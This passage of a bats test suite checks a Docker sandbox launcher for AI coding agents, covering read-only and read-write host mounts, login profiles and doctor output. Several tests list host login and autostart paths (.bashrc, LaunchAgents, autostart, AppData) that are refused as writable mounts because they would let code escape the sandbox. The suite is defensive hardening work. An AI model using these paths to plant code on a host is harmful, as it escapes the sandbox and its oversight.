    FAKE_CODEX_VERSION=1.2.3 bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=9.9.9 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_docker_ran "--build-arg CODEX_VERSION=9.9.9"
    refute_docker_ran "WITH_APPTAINER"
}

@test "--sandbox-doctor says whether Apptainer would run, without being asked" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "apptainer in image  no — add it with: claude-sandbox --sandbox-upgrade --with-apptainer"
    assert_output_contains "nested containers   ok — run Apptainer with --sandbox-apptainer"
    bash "$(installer claude)" --with-apptainer >/dev/null 2>&1
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "apptainer in image  yes"
}

@test "--sandbox-doctor names the AppArmor profile a session would run under" {
    cd "$PROJECT"
    export FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1 FAKE_DOCKER_APPARMOR_LOADED="sandbox-userns"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "nested containers   ok (AppArmor profile sandbox-userns)"
    export FAKE_DOCKER_USERNS_RESTRICTED='' FAKE_DOCKER_APPARMOR_LOADED=''
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "nested containers   ok (AppArmor: unconfined)"
}

@test "--sandbox-doctor reports a missing AppArmor profile, and where the fix is" {
    cd "$PROJECT"
    export FAKE_DOCKER_APPARMOR=1 FAKE_DOCKER_USERNS_RESTRICTED=1
    run bash "$LAUNCH" --sandbox-doctor
    # Reported, never fatal: doctor is for finding out.
    assert_success
    assert_output_contains "nested containers   UNAVAILABLE"
    assert_output_contains "with --sandbox-apptainer prints the commands"
}

@test "--sandbox-help documents --sandbox-apptainer and its environment" {
    run bash "$LAUNCH" --sandbox-help
    assert_success
    assert_output_contains "--sandbox-apptainer [args...]"
    assert_output_contains "SANDBOX_APPTAINER=1"
    assert_output_contains "SANDBOX_APPARMOR_PROFILE=N"
}

# --- --sandbox-ro (read-only host mounts) -----------------------------------
# The flag mounts a host directory or file read-only at its own path. These pin
# down that it happens only when asked, lands at the physical path, refuses the
# paths that would widen what the agent can read or write, and survives the
# tmux round trip.

# The physical path, as the launcher will mount it. On macOS $TESTDIR is under
# /var/folders, which is really /private/var.
phys() { (cd "$1" && pwd -P); }

ro_setup() {
    DATA="$TESTDIR/shared data"
    mkdir -p "$DATA"
    echo shared > "$DATA/in.csv"
    DATA=$(phys "$DATA")
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"
}

@test "no read-only mount unless --sandbox-ro is given" {
    ro_setup
    run bash "$LAUNCH"
    assert_success
    argv_lacks ":ro"
    refute_output_contains "read-only:"
}

@test "--sandbox-ro mounts the path read-only, at its own path, and says so" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$DATA"
    assert_success
    argv_has "-v"
    argv_has "$DATA:$DATA:ro"
    assert_output_contains "read-only: $DATA"
    # The hardening is untouched by the feature.
    argv_has "--cap-drop=ALL"
    argv_has "--security-opt=no-new-privileges"
}

@test "--sandbox-ro=PATH is the same flag" {
    ro_setup
    run bash "$LAUNCH" "--sandbox-ro=$DATA"
    assert_success
    argv_has "$DATA:$DATA:ro"
}

@test "--sandbox-ro is repeatable, and the mounts keep their order" {
    ro_setup
    mkdir -p "$TESTDIR/second"
    local second; second=$(phys "$TESTDIR/second")
    run bash "$LAUNCH" --sandbox-ro "$DATA" "--sandbox-ro=$second"
    assert_success
    argv_has "$DATA:$DATA:ro"
    argv_has "$second:$second:ro"
    local a b
    a=$(grep -nxF -- "$DATA:$DATA:ro" "$FAKE_DOCKER_ARGV" | cut -d: -f1)
    b=$(grep -nxF -- "$second:$second:ro" "$FAKE_DOCKER_ARGV" | cut -d: -f1)
    [ "$a" -lt "$b" ] || fail_with "expected $DATA before $second in argv"
}

@test "the same path given twice is mounted once" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$DATA" --sandbox-ro "$DATA/"
    assert_success
    [ "$(grep -cxF -- "$DATA:$DATA:ro" "$FAKE_DOCKER_ARGV")" -eq 1 ] \
        || fail_with "expected exactly one mount of $DATA"
}

@test "a relative path resolves against the current directory" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "../shared data"
    assert_success
    argv_has "$DATA:$DATA:ro"
    argv_lacks "../shared data"
}

@test "a symlinked directory is mounted at its physical path" {
    ro_setup
    ln -s "$DATA" "$TESTDIR/alias"
    run bash "$LAUNCH" --sandbox-ro "$TESTDIR/alias"
    assert_success
    argv_has "$DATA:$DATA:ro"
    argv_lacks "alias"
}

@test "a single file can be mounted read-only" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$DATA/in.csv"
    assert_success
    argv_has "$DATA/in.csv:$DATA/in.csv:ro"
}

@test "a link to a file is mounted as the file it names, and judged as that file" {
    # A file had only its directory resolved. A link was then judged by where
    # the link is and mounted as what it points at: docker follows one.
    ro_setup
    ln -s "$DATA/in.csv" "$PROJECT/notes.csv"
    run bash "$LAUNCH" --sandbox-ro ./notes.csv
    assert_success
    assert_output_contains "read-only: $DATA/in.csv"
    argv_has "$DATA/in.csv:$DATA/in.csv:ro"
    argv_lacks "notes.csv"
    # Read-write the same.
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --sandbox-rw "$PROJECT/notes.csv"
    assert_success
    assert_output_contains "read-write: $DATA/in.csv"
    argv_has "$DATA/in.csv:$DATA/in.csv"
    argv_lacks "notes.csv"
    # Through two links, the second relative to where the first one is, and
    # through a directory that is itself a link.
    mkdir -p "$PROJECT/sub"
    ln -s "../notes.csv" "$PROJECT/sub/again.csv"
    ln -s "$PROJECT/sub" "$TESTDIR/sub-alias"
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --sandbox-ro "$TESTDIR/sub-alias/again.csv"
    assert_success
    argv_has "$DATA/in.csv:$DATA/in.csv:ro"
    argv_lacks "again.csv"
    # The same file by two names is one mount.
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --sandbox-ro ./notes.csv --sandbox-ro "$DATA/in.csv"
    assert_success
    [ "$(grep -cxF -- "$DATA/in.csv:$DATA/in.csv:ro" "$FAKE_DOCKER_ARGV")" -eq 1 ] || fail_with "mounted more than once"
}

@test "a link to a file in a place that is refused is refused as the file itself is" {
    ro_setup
    local home; home=$(phys "$HOME")
    echo 'export X=1' > "$HOME/.bashrc"
    ln -s "$HOME/.bashrc" "$PROJECT/out.log"
    : > "$FAKE_DOCKER_LOG"
    # As it is refused by its own name.
    run bash "$LAUNCH" --sandbox-rw "$HOME/.bashrc"
    assert_failure
    assert_output_contains "--sandbox-rw: $home/.bashrc is where your host keeps what it runs at login; writable, it escapes the sandbox"
    run bash "$LAUNCH" --sandbox-rw ./out.log
    assert_failure
    assert_output_contains "--sandbox-rw: $home/.bashrc is where your host keeps what it runs at login; writable, it escapes the sandbox"
    refute_docker_ran 'docker run'
    # A link to nothing is a path that is not there, and so is one that goes
    # round in a circle.
    ln -s "$TESTDIR/nowhere" "$PROJECT/dangling"
    run bash "$LAUNCH" --sandbox-ro ./dangling
    assert_failure
    assert_output_contains "--sandbox-ro: ./dangling does not exist"
    ln -s loop-b "$PROJECT/loop-a"; ln -s loop-a "$PROJECT/loop-b"
    run bash "$LAUNCH" --sandbox-ro ./loop-a
    assert_failure
    assert_output_contains "--sandbox-ro: ./loop-a does not exist"
    refute_docker_ran 'docker run'
}

@test "a plain file is mounted exactly as v1.8.1 mounted it" {
    ro_setup
    local old="$TESTDIR/old-launcher"
    sed -n '/^__asset_ASSET_LAUNCHER() {$/,/^__SANDBOX_ASSET_EOF__$/p' "$REPO_ROOT/tests/fixtures/v1.8.1/claude.sh" | sed '1,2d;$d' > "$old"
    [ -s "$old" ] || fail_with "no launcher in the v1.8.1 fixture"
    cp "$DATA/in.csv" "$PROJECT/local.csv"
    local which
    for which in "$old" "$LAUNCH"; do
        : > "$FAKE_DOCKER_ARGV"
        run bash "$which" --sandbox-ro "$DATA/in.csv" --sandbox-rw ./local.csv
        assert_success
        # The container's name carries the second it was made in.
        grep -v -e '-testuser-' "$FAKE_DOCKER_ARGV" > "$TESTDIR/argv.$(basename "$which")"
        printf '%s\n' "$output" > "$TESTDIR/out.$(basename "$which")"
    done
    diff "$TESTDIR/argv.old-launcher" "$TESTDIR/argv.$(basename "$LAUNCH")" || fail_with "the docker arguments differ from v1.8.1's"
    diff "$TESTDIR/out.old-launcher" "$TESTDIR/out.$(basename "$LAUNCH")" || fail_with "the output differs from v1.8.1's"
}

@test "a path that does not exist is refused, and nothing starts" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-ro "$TESTDIR/nope"
    assert_failure
    assert_output_contains "--sandbox-ro: $TESTDIR/nope does not exist"
    refute_docker_ran 'docker run'
}

@test "a system path is refused" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    # /usr, not /etc: on macOS /etc, /tmp and /var are symlinks into /private,
    # so they resolve to a path that is not a system one inside the container
    # (and is mounted there, under its physical name — the same thing that
    # happens to the project mount).
    run bash "$LAUNCH" --sandbox-ro /usr
    assert_failure
    assert_output_contains "/usr is a system path inside the container"
    refute_docker_ran 'docker run'
}

@test "the home directory is refused even when HOME names it through a symlink" {
    # What the macOS CI runner does by accident (its temp tree is under
    # /var/folders, really /private/var/folders), reproduced on purpose: the
    # mount source is resolved physically, so the home it is compared against
    # must be too, or the refusal silently stops applying.
    ro_setup
    ln -s "$(phys "$TESTDIR")" "$TESTDIR/alias"
    : > "$FAKE_DOCKER_LOG"
    HOME="$TESTDIR/alias/home" run bash "$LAUNCH" --sandbox-ro "$(phys "$HOME")"
    assert_failure
    assert_output_contains "contains your home directory"
    refute_docker_ran 'docker run'
}

@test "the home directory is refused, and so is anything above it" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-ro "$HOME"
    assert_failure
    assert_output_contains "contains your home directory"
    assert_output_contains "read-only is not confidentiality"
    run bash "$LAUNCH" --sandbox-ro "$TESTDIR"
    assert_failure
    assert_output_contains "contains your home directory"
    refute_docker_ran 'docker run'
}

@test "the project itself is refused" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-ro .
    assert_failure
    assert_output_contains "is the project, which is already mounted writable"
    refute_docker_ran 'docker run'
}

@test "a directory containing the project is mounted, and the launch warns about it" {
    ro_setup
    mkdir -p "$TESTDIR/tree/proj"
    cd "$TESTDIR/tree/proj"
    local tree proj
    tree=$(phys "$TESTDIR/tree")
    proj=$(phys "$TESTDIR/tree/proj")
    # HOME is moved aside so the home rule does not answer first: this is the
    # project rule under test. XDG_* keep the launcher's own state where it was.
    HOME="$TESTDIR/elsewhere" run bash "$LAUNCH" --sandbox-ro ..
    assert_success
    argv_has "$tree:$tree:ro"
    # The project's own writable mount is still there; docker lays it on top.
    argv_has "$proj:$proj"
    assert_output_contains "read-only: $tree"
    assert_output_contains "warning: $tree contains the project, which stays writable;"
    assert_output_contains "other projects included, is readable by the agent"
}

@test "a path beside the project, not above it, gets no warning" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$DATA"
    assert_success
    refute_output_contains "warning:"
    # A shared prefix is not containment: /x/proj-data does not hold /x/proj.
    mkdir -p "$PROJECT-data"
    run bash "$LAUNCH" --sandbox-ro "$PROJECT-data"
    assert_success
    refute_output_contains "contains the project"
}

@test "under SANDBOX_WORKDIR, a parent of the project says where it is writable" {
    ro_setup
    mkdir -p "$TESTDIR/tree/proj"
    cd "$TESTDIR/tree/proj"
    local tree; tree=$(phys "$TESTDIR/tree")
    # The project is mounted at /workspace, so its own path under the parent
    # shows through read-only; the warning has to say so.
    HOME="$TESTDIR/elsewhere" SANDBOX_WORKDIR=/workspace run bash "$LAUNCH" --sandbox-ro ..
    assert_success
    argv_has "$tree:$tree:ro"
    assert_output_contains "warning: $tree contains the project, which is writable only at /workspace;"
}

@test "SANDBOX_WORKDIR does not change which directory counts as the project" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    SANDBOX_WORKDIR=/workspace run bash "$LAUNCH" --sandbox-ro .
    assert_failure
    assert_output_contains "is the project"
    refute_docker_ran 'docker run'
}

@test "a path inside the project is accepted, and pins that part read-only" {
    ro_setup
    mkdir -p "$PROJECT/fixtures"
    local fx; fx=$(phys "$PROJECT/fixtures")
    run bash "$LAUNCH" --sandbox-ro fixtures
    assert_success
    argv_has "$fx:$fx:ro"
}

@test "--sandbox-ro is stripped rather than passed to the agent" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$DATA" --dangerously-skip-permissions
    assert_success
    argv_has "--dangerously-skip-permissions"
    argv_lacks "--sandbox-ro"
}

@test "--sandbox-ro is only honoured in first position" {
    ro_setup
    run bash "$LAUNCH" --print --sandbox-ro /etc
    assert_success
    argv_has "--sandbox-ro"
    argv_has "/etc"
    argv_lacks ":ro"
}

@test "--sandbox-ro without a path is refused" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-ro
    assert_failure
    assert_output_contains "--sandbox-ro needs a path"
    refute_docker_ran 'docker run'
}

@test "--sandbox-ro composes with --sandbox-git and --sandbox-docker in any order" {
    ro_setup
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-docker --sandbox-ro "$DATA" --sandbox-git
    assert_success
    argv_has "$DATA:$DATA:ro"
    argv_has "$FAKE_SOCK:/var/run/docker.sock"
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --sandbox-git --sandbox-docker "--sandbox-ro=$DATA"
    assert_success
    argv_has "$DATA:$DATA:ro"
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
}

@test "--sandbox-ro composes with --sandbox-tmux by re-emitting the resolved flag" {
    ro_setup
    # Given relative, carried absolute: the session re-runs the launcher, and
    # %q keeps the space in the path as one argument.
    run bash "$LAUNCH" --sandbox-ro "../shared data" --sandbox-tmux
    assert_success
    tmux_log_has "--sandbox-ro=$(printf '%q' "$DATA")"
    refute_tmux_log "../shared"
}

@test "a refused path creates no tmux session" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$TESTDIR/nope" --sandbox-tmux
    assert_failure
    assert_output_contains "does not exist"
    refute_tmux_log "new-session"
}

@test "--sandbox-doctor lists read-only mounts, and says why one would be refused" {
    ro_setup
    run bash "$LAUNCH" --sandbox-ro "$DATA" --sandbox-ro "$TESTDIR/nope" --sandbox-ro . --sandbox-doctor
    assert_success
    assert_output_contains "read-only mount     $DATA -> $DATA"
    assert_output_contains "$TESTDIR/nope REFUSED — does not exist"
    assert_output_contains ". REFUSED — "
    assert_output_contains "is the project"
    refute_docker_ran 'docker run -it'
}

@test "--sandbox-doctor notes a read-only mount that contains the project" {
    ro_setup
    mkdir -p "$TESTDIR/tree/proj"
    cd "$TESTDIR/tree/proj"
    local tree; tree=$(phys "$TESTDIR/tree")
    HOME="$TESTDIR/elsewhere" run bash "$LAUNCH" --sandbox-ro .. --sandbox-doctor
    assert_success
    assert_output_contains "read-only mount     $tree -> $tree (contains the project, which stays writable)"
}

@test "the codex launcher takes --sandbox-ro too" {
    bash "$(installer codex)" >/dev/null 2>&1
    ro_setup
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-ro "$DATA"
    assert_success
    argv_has "$DATA:$DATA:ro"
    argv_has "codex-config-testuser:/home/agent/.codex"
    argv_lacks "--sandbox-ro"
}

# --- --sandbox-rw (read-write host mounts) ----------------------------------
# The same machinery as --sandbox-ro, writable. What these add is the one rule
# read-only does not need: the host *runs* some of what is under home, so a
# writable mount there is a way out of the sandbox, and is refused.

@test "--sandbox-rw mounts the path read-write, at its own path, and says so" {
    ro_setup
    run bash "$LAUNCH" --sandbox-rw "$DATA"
    assert_success
    argv_has "$DATA:$DATA"
    argv_lacks "$DATA:$DATA:ro"
    assert_output_contains "read-write: $DATA"
    refute_output_contains "warning:"
    argv_has "--cap-drop=ALL"
    argv_has "--security-opt=no-new-privileges"
}

@test "--sandbox-rw=PATH, relative, repeated, and a file" {
    ro_setup
    run bash "$LAUNCH" "--sandbox-rw=../shared data" --sandbox-rw "$DATA/in.csv" --sandbox-rw "$DATA/"
    assert_success
    argv_has "$DATA/in.csv:$DATA/in.csv"
    [ "$(grep -cxF -- "$DATA:$DATA" "$FAKE_DOCKER_ARGV")" -eq 1 ] \
        || fail_with "expected exactly one mount of $DATA"
    argv_lacks "../shared data"
}

@test "--sandbox-rw refuses what --sandbox-ro refuses" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-rw "$TESTDIR/nope"
    assert_failure
    assert_output_contains "--sandbox-rw: $TESTDIR/nope does not exist"
    run bash "$LAUNCH" --sandbox-rw /usr
    assert_failure
    assert_output_contains "/usr is a system path inside the container"
    run bash "$LAUNCH" --sandbox-rw "$HOME"
    assert_failure
    assert_output_contains "contains your home directory, which holds what your host runs at login"
    run bash "$LAUNCH" --sandbox-rw "$TESTDIR"
    assert_failure
    assert_output_contains "contains your home directory"
    run bash "$LAUNCH" --sandbox-rw .
    assert_failure
    assert_output_contains "is the project, which is already mounted writable"
    refute_docker_ran 'docker run'
}

@test "--sandbox-rw refuses home's hidden entries, ~/Library and ~/AppData, at any depth" {
    ro_setup
    mkdir -p "$HOME/.config/autostart" "$HOME/.local/bin" "$HOME/Library/LaunchAgents" "$HOME/AppData/Roaming"
    : > "$HOME/.bashrc"
    : > "$FAKE_DOCKER_LOG"
    local p
    for p in .config .config/autostart .local/bin .bashrc Library Library/LaunchAgents AppData AppData/Roaming; do
        run bash "$LAUNCH" --sandbox-rw "$HOME/$p"
        assert_failure
        assert_output_contains "is where your host keeps what it runs at login"
    done
    refute_docker_ran 'docker run'
}

@test "--sandbox-rw sees through a symlink into a hidden home directory" {
    # Resolved physically, so an innocently named link is no way around it.
    ro_setup
    mkdir -p "$HOME/.config"
    ln -s "$HOME/.config" "$TESTDIR/settings"
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-rw "$TESTDIR/settings"
    assert_failure
    assert_output_contains "is where your host keeps what it runs at login"
    refute_docker_ran 'docker run'
}

@test "--sandbox-rw allows ordinary directories under home, hidden names deeper down included" {
    ro_setup
    mkdir -p "$HOME/data" "$HOME/dev/other/.cache" "$HOME/Library-notes"
    local p
    for p in data dev/other/.cache Library-notes; do
        run bash "$LAUNCH" --sandbox-rw "$HOME/$p"
        assert_success
        argv_has "$(phys "$HOME/$p"):$(phys "$HOME/$p")"
    done
}

@test "--sandbox-ro still allows a hidden home directory; only writing is refused" {
    ro_setup
    mkdir -p "$HOME/.config/tool"
    local cfg; cfg=$(phys "$HOME/.config/tool")
    run bash "$LAUNCH" --sandbox-ro "$cfg"
    assert_success
    argv_has "$cfg:$cfg:ro"
}

@test "a path given to both --sandbox-ro and --sandbox-rw is refused" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-ro "$DATA" --sandbox-rw "$DATA/"
    assert_failure
    assert_output_contains "--sandbox-rw: $DATA is also given to --sandbox-ro; pick one"
    refute_docker_ran 'docker run'
}

@test "read-only and read-write mounts nest either way" {
    ro_setup
    mkdir -p "$DATA/out" "$DATA/out/pinned"
    local out pinned
    out=$(phys "$DATA/out")
    pinned=$(phys "$DATA/out/pinned")
    run bash "$LAUNCH" --sandbox-ro "$DATA" --sandbox-rw "$out" --sandbox-ro "$pinned"
    assert_success
    argv_has "$DATA:$DATA:ro"
    argv_has "$out:$out"
    argv_has "$pinned:$pinned:ro"
}

@test "a read-write directory containing the project is mounted, with a warning" {
    ro_setup
    mkdir -p "$TESTDIR/tree/proj"
    cd "$TESTDIR/tree/proj"
    local tree; tree=$(phys "$TESTDIR/tree")
    HOME="$TESTDIR/elsewhere" run bash "$LAUNCH" --sandbox-rw ..
    assert_success
    argv_has "$tree:$tree"
    assert_output_contains "read-write: $tree"
    assert_output_contains "warning: $tree contains the project;"
    assert_output_contains "everything under it, other projects included, is writable by the agent"
}

@test "--sandbox-rw is stripped, composes with the other flags, and only counts in first position" {
    ro_setup
    run bash "$LAUNCH" --sandbox-git --sandbox-rw "$DATA" --sandbox-docker --dangerously-skip-permissions
    assert_success
    argv_has "$DATA:$DATA"
    argv_has "--dangerously-skip-permissions"
    argv_lacks "--sandbox-rw"
    : > "$FAKE_DOCKER_ARGV"
    run bash "$LAUNCH" --print --sandbox-rw "$DATA"
    assert_success
    argv_has "--sandbox-rw"
    argv_lacks "$DATA:$DATA"
}

@test "--sandbox-rw without a path is refused" {
    ro_setup
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-rw
    assert_failure
    assert_output_contains "--sandbox-rw needs a path"
    refute_docker_ran 'docker run'
}

@test "--sandbox-rw composes with --sandbox-tmux by re-emitting the resolved flag" {
    ro_setup
    run bash "$LAUNCH" --sandbox-rw "../shared data" --sandbox-tmux
    assert_success
    tmux_log_has "--sandbox-rw=$(printf '%q' "$DATA")"
    refute_tmux_log "../shared"
}

@test "--sandbox-doctor lists read-write mounts, and says why one would be refused" {
    ro_setup
    mkdir -p "$HOME/.config"
    run bash "$LAUNCH" --sandbox-ro "$DATA/in.csv" --sandbox-rw "$DATA" --sandbox-rw "$HOME/.config" --sandbox-doctor
    assert_success
    assert_output_contains "read-only mount     $DATA/in.csv -> $DATA/in.csv"
    assert_output_contains "read-write mount    $DATA -> $DATA"
    assert_output_contains "read-write mount    $HOME/.config REFUSED — "
    assert_output_contains "is where your host keeps what it runs at login"
    refute_docker_ran 'docker run -it'
}

@test "the codex launcher takes --sandbox-rw too" {
    bash "$(installer codex)" >/dev/null 2>&1
    ro_setup
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-rw "$DATA"
    assert_success
    argv_has "$DATA:$DATA"
    argv_has "codex-config-testuser:/home/agent/.codex"
    argv_lacks "--sandbox-rw"
}

# --- login profiles --------------------------------------------------------
# --sandbox-profile NAME is a second login: a different config volume, and
# nothing else different. The default login must not move by a character, or
# everybody who upgrades is logged out.

@test "with no profile the launch names none and creates no volume" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    argv_has "claude-config-testuser:/home/agent/.claude"
    refute_output_contains 'profile'
    refute_docker_ran 'volume create'
    grep -qE '^claude-testuser-my-project-[0-9]+$' "$FAKE_DOCKER_ARGV" \
        || fail_with "the default container name changed"
}

@test "--sandbox-profile swaps the config volume and keeps the shared binary volume" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work --dangerously-skip-permissions
    assert_success
    argv_has "claude-profile-work-testuser:/home/agent/.claude"
    argv_has "claude-local-testuser:/home/agent/.local"
    # (Asked of the session alone: the default login's volume is mounted, on
    # its own, by the container that prepares the shared store.)
    if session_argv | grep -qxF -- "claude-config-testuser:/home/agent/.claude"; then
        fail_with "the default login's config volume is mounted into the profile's session"
    fi
    # Consumed by the launcher: the agent sees neither the flag nor the name.
    argv_lacks "--sandbox-profile"
    [ "$(tail -n 3 "$FAKE_DOCKER_ARGV" | tr '\n' ' ')" = "claude-sandbox-testuser claude --dangerously-skip-permissions " ] \
        || fail_with "the agent's arguments are not what was passed: $(tail -n 3 "$FAKE_DOCKER_ARGV" | tr '\n' ' ')"
}

@test "--sandbox-profile=NAME is the same flag" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile=work
    assert_success
    argv_has "claude-profile-work-testuser:/home/agent/.claude"
}

@test "SANDBOX_PROFILE selects a profile, the flag beats it, and default undoes it" {
    cd "$PROJECT"
    SANDBOX_PROFILE=work run bash "$LAUNCH"
    assert_success
    argv_has "claude-profile-work-testuser:/home/agent/.claude"

    : > "$FAKE_DOCKER_ARGV"
    SANDBOX_PROFILE=work run bash "$LAUNCH" --sandbox-profile personal
    assert_success
    argv_has "claude-profile-personal-testuser:/home/agent/.claude"
    argv_lacks "claude-profile-work-testuser:/home/agent/.claude"

    : > "$FAKE_DOCKER_ARGV"
    SANDBOX_PROFILE=work run bash "$LAUNCH" --sandbox-profile default
    assert_success
    argv_has "claude-config-testuser:/home/agent/.claude"
    refute_output_contains 'profile'

    : > "$FAKE_DOCKER_ARGV"
    SANDBOX_PROFILE='' run bash "$LAUNCH"
    assert_success
    argv_has "claude-config-testuser:/home/agent/.claude"
}

@test "a new profile is created out loud, and a known one is only named" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    assert_output_contains 'profile work is new: it starts with no login and no settings'
    assert_output_contains 'claude-sandbox --sandbox-delete-profile work'
    assert_docker_ran 'docker volume create claude-profile-work-testuser'

    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    assert_output_contains 'sandbox: profile work'
    refute_output_contains 'is new'
    [ "$(count_docker_calls 'docker volume create')" -eq 1 ] \
        || fail_with "the volume was created more than once"
}

@test "a name that is not a usable profile is refused before docker runs anything" {
    cd "$PROJECT"
    local bad
    for bad in Work my-work a.b _x 'two words' 'a/b' abcdefghijklmnopqrstuvwxyz0123456; do
        : > "$FAKE_DOCKER_LOG"
        run bash "$LAUNCH" --sandbox-profile "$bad"
        assert_failure
        assert_output_contains "\"$bad\" is not a usable profile name"
        refute_docker_ran 'docker run'
        refute_docker_ran 'volume create'
    done
    # 32 characters is the limit, and is allowed.
    run bash "$LAUNCH" --sandbox-profile abcdefghijklmnopqrstuvwxyz012345
    assert_success
}

@test "a bad name in the environment is refused too, not quietly ignored" {
    cd "$PROJECT"
    SANDBOX_PROFILE=Work run bash "$LAUNCH"
    assert_failure
    assert_output_contains '"Work" is not a usable profile name'
    refute_docker_ran 'docker run'
}

@test "--sandbox-profile with no name is a mistake, not the default login" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile
    assert_failure
    assert_output_contains '--sandbox-profile needs a name'
    run bash "$LAUNCH" --sandbox-profile=
    assert_failure
    assert_output_contains '--sandbox-profile needs a name'
    run bash "$LAUNCH" --sandbox-profile ''
    assert_failure
    assert_output_contains '--sandbox-profile needs a name'
    refute_docker_ran 'docker run'
}

@test "the container is named for its profile" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    grep -qE '^claude-testuser-my-project-work-[0-9]+$' "$FAKE_DOCKER_ARGV" \
        || fail_with "no container name carrying the profile"
}

@test "--sandbox-profile composes with the other flags in any order" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/o/r.git FAKE_GIT_CRED_USER=u FAKE_GIT_CRED_PASS=secret
    run bash "$LAUNCH" --sandbox-git --sandbox-profile work --sandbox-no-gpu -p hi
    assert_success
    argv_has "claude-profile-work-testuser:/home/agent/.claude"
    container_env_has "SANDBOX_GIT_TOKEN=secret"
    [ "$(tail -n 2 "$FAKE_DOCKER_ARGV" | tr '\n' ' ')" = "-p hi " ] || fail_with "agent arguments were disturbed"
}

@test "the codex launcher takes --sandbox-profile too" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-profile work
    assert_success
    assert_output_contains 'profile work is new'
    assert_docker_ran 'docker volume create codex-profile-work-testuser'
    argv_has "codex-profile-work-testuser:/home/agent/.codex"
    argv_lacks "codex-config-testuser:/home/agent/.codex"
}

@test "a profile gets a tmux session of its own in the same directory" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has 'new-session -d -s claude-my-project '
    : > "$FAKE_TMUX_LOG"
    # Without the profile in the name this would attach to the session above,
    # and the "work" session would be logged in as the default account.
    run bash "$LAUNCH" --sandbox-profile work --sandbox-tmux
    assert_success
    tmux_log_has 'new-session -d -s claude-my-project@work '
    refute_output_contains 'attaching to the existing session'
    : > "$FAKE_TMUX_LOG"
    run bash "$LAUNCH" --sandbox-profile work --sandbox-tmux
    assert_success
    assert_output_contains 'attaching to the existing session claude-my-project@work'
    refute_tmux_log 'new-session'
}

@test "the profile reaches the tmux session, and an empty one is spelled out" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work --sandbox-tmux --dangerously-skip-permissions
    assert_success
    tmux_log_has 'SANDBOX_PROFILE=work '
    # The flag was consumed; only the environment carries it into the pane.
    refute_tmux_log '--sandbox-profile'
    # The volume exists before the session does, so "new" is said at the
    # prompt and not only inside a pane nobody is looking at.
    assert_output_contains 'profile work is new'
    assert_docker_ran 'docker volume create claude-profile-work-testuser'

    : > "$FAKE_TMUX_LOG"; rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"
    # A tmux server started under SANDBOX_PROFILE=work would otherwise hand
    # that to this pane, which asked for the default login.
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has "SANDBOX_PROFILE='' "
}

@test "--sandbox-doctor names the profile and does not create it" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains 'login profile       default'
    refute_output_contains 'other profiles'

    run bash "$LAUNCH" --sandbox-profile work --sandbox-doctor
    assert_success
    assert_output_contains 'login profile       work'
    assert_output_contains 'volume claude-profile-work-testuser not created yet'
    assert_output_contains 'volume claude-local-testuser ok'
    refute_docker_ran 'volume create'

